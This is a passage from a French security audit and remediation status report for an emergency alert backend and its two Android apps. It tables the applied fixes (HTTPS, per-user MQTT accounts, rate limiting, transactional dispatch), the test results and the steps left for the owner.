| 8 | ✅ | Journaux HTTP en `NONE` hors debug (deux apps). **Écart** : les repères `MesureTestC` sont gardés **en debug seulement** au lieu d'être supprimés, car `tests-terrain/collecte.sh` et `coupure.sh` les lisent ; les 3 tests sont réparés par `isReturnDefaultValues` |
| 9 | ✅ | 5xx : message générique, détail dans les journaux |
| 10 | ✅ | `express-rate-limit` : login (IP + email, pour ne pas bloquer tout un NAT opérateur), inscriptions, création d'alerte (par compte) |
| 11 | ✅ | `npm audit fix` : 0 vulnérabilité ; propriété de `node_modules/` rendue à l'utilisateur |
| 12 | ✅ | `STRATEGIE_RECHERCHE=sql` par défaut |
| 13 | ✅ | Durée d'intervention calculée et historisée (test dédié : 12 min) |
| 14 | ✅ | Plus d'insertion de notification par secouriste. Les 1,3 M lignes existantes en base de dev n'ont **pas** été purgées |
| 15 | ✅ | Acceptation gardée (`statut='proposee'`, alerte `en_attente`), annulation qui clôt les propositions et prévient les secouristes, relance seulement si l'alerte attend encore |
| 16 | ✅ | Hors service envoyé à la déconnexion (3 s max) ; au lancement, état relu sur le serveur (repli : dernière valeur locale) ; en service seulement juste après un login. À vérifier sur téléphone |
| 17 | ✅ | `MainActivity` non exportée ; Compose, `paho.android.service`, `WRITE_EXTERNAL_STORAGE` et `ui/theme/` retirés |
| 18 | ✅ | Migration `010` (appliquée à la base de dev) + `schema.sql` |
| 19 | ✅ | `tests/integration/securite-audit.test.js` (9 tests) + tests d'alertes et de proches mis à jour |

**À faire de ton côté :**
- réinstaller les deux apps (`./gradlew installDebug`), car `local.properties` contient
  maintenant le compte MQTT « applications » ;
- se reconnecter dans les apps et dans l'espace admin (nouveau `JWT_SECRET`) ;
- valider sur téléphone le cycle complet : alerte, proposition, acceptation, statuts,
  clôture, annulation, recherche et invitation d'un proche.

### Étape 2 : largement appliquée le 2026-10-25 (branche `audit-securite`)

Vérification : **backend 160/160**, **app citoyen 48/48**, **app secouriste 13/13**
(elle n'en avait aucun). Surcouche de production testée en local
(`DOMAINE=localhost`) : HTTPS via Caddy, redirection HTTP, espaces web, ports
directs fermés, MQTT sur WSS avec isolement des comptes, sauvegarde réussie. Test
de bout en bout sur le broker de dev : un citoyen ne reçoit que ses messages, ne
peut rien publier, et un mauvais mot de passe est refusé.

| # | Chantier | Statut | Détail |
|---|---|---|---|
| 1 | HTTPS de bout en bout | ✅ | `docker-compose.prod.yml` + Caddy (Let's Encrypt, HSTS) ; apps : URL HTTPS/WSS obligatoires en release (build bloqué sinon), trafic en clair autorisé en debug seulement ; `trust proxy`, CORS restreint. **Il manque un nom de domaine** |
| 2 | MQTT par utilisateur | ✅ | Un compte par citoyen/secouriste (mot de passe dérivé HMAC, remis au login), ACL `%u`, `use_username_as_clientid`, MQTT sur WSS via le port 443. Position du secouriste envoyée au seul citoyen secouru (`suivi/citoyen/{id}`). **Corrige complètement C1** |
| 3 | Cycle de vie transactionnel | ✅ | Étape 1 + `relancerDispatch` transactionnel + unicité de l'alerte active garantie par la base (test de course : 3 envois simultanés → 1 créé) |
| 4 | Escalade | ✅ | Rayon maximal (25 km), citoyen prévenu une fois, relance toutes les 10 s, resollicitation après 5 min, « Sans secouriste » dans l'admin, numéros d'urgence configurables (**à renseigner**). **Corrige C8** |
| 5 | Notifications résilientes | ⚠️ partiel | Fait : nouvelle tentative de la première connexion MQTT (défaut découvert en cours de route : Paho n'y réessayait jamais), repli sur `lastLocation` pour le SOS, bouton SMS si l'envoi échoue. **En attente de ta décision** : push FCM (projet Firebase) et numéro qui recevra les SMS |
| 6 | App secouriste | ⚠️ partiel | Fait : `errorBody()` partout, service de premier plan sûr sur Android 14+, GPS adaptatif, bouton de rapport, fragment détaché, 12 tests. Reste : ViewModels (logique encore dans les écrans) |
| 7 | Socle Android commun | ⏳ | Pas commencé : refactorisation lourde à deux dépôts, à planifier |
| 8 | Chaîne de livraison | ⚠️ partiel | CI GitHub Actions sur les trois dépôts. Reste : signature release (keystore), R8 (règles à valider sur appareil), remontée des plantages |
| 9 | Exploitation | ⚠️ partiel | Fait : sauvegardes quotidiennes (rotation 14 j), migrations suivies au démarrage, image non-root, healthcheck. Reste : copie des sauvegardes **hors du serveur**, journaux structurés, supervision, purge des données personnelles |
| 10 | Dette backend | ⚠️ partiel | Fait : `validate()` commun, `pg_trgm`, index (010, 012). Reste : sortir le SQL des routes vers les services |
| 11 | Cartographie | ⏳ | En attente : choix d'un fournisseur de tuiles (ou cache hors ligne de la ville pilote) |

**À faire de ton côté avant un pilote :**
- réinstaller les deux apps : les identifiants MQTT sont maintenant personnels, et
  `local.properties` n'a plus de compte partagé ;
- pour la mise en ligne, renseigner dans le `.env` du serveur : `DOMAINE`,
  `ACME_EMAIL`, `NUMEROS_URGENCE` ; et dans `local.properties` des apps :
  `releaseApiBaseUrl`, `releaseMqttUrl` et, si besoin, `smsSecours`.

---

*Audit initial en lecture seule (§1 à §4) : aucun fichier source n'avait été modifié. Seules les notes de
développement ([C] et [B]) avaient été mises à jour, pour décrire l'app secouriste. Preuve de C3 exécutée dans un conteneur jetable ; requêtes en lecture seule sur la base de dev pour
les chiffres de 3.2. Le §5 suit les correctifs appliqués ensuite.*
